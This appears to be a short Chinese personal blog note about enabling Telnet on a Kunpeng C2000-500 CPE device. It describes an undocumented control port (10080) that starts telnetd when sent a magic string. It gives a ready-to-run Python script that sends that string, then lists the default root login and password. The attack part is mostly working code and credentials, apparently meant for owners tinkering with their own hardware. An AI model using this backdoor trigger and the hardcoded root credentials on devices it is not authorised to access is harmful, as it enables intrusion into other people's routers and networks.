---
title: '鲲鹏 C2000-500 CPE 开启 Telnet 记录'
description: '随手记一下鲲鹏 C2000-500 CPE 开启 Telnet、参考 Python 脚本和默认账密。'
pubDate: '2026-12-18'
updatedDate: '2026-12-18'
category: misc
---

随手记一下鲲鹏 C2000-500 CPE 开 Telnet，已经忘了是从哪里扒下来的了，但是最新版本的固件似乎仍然适用。

在网上搜了一圈没看到有人提及这个，那就记录一下吧。

## 原理

这台设备在 `10080` 端口留了一个控制用的 TCP Server，连上去直接发一条 ASCII 编码的 `cpe_telnetd_enable=meig12345678` 就能把 `telnetd` 拉起来，成功的话响应会是 `OK`。

## 参考实现

```python
#!/usr/bin/env python3
import socket

HOST = "192.168.66.1"
PORT = 10080
CMD = b"cpe_telnetd_enable=meig12345678"

if __name__ == "__main__":
    with socket.create_connection((HOST, PORT), timeout=3) as sock:
        sock.sendall(CMD)
        print(sock.recv(1024).decode(errors="replace").strip())
```

## 登录

直接 `telnet` 连过去：

```shell
telnet 192.168.66.1
```

默认账密：

- 用户名：`root`
- 密码：`oelinux123`
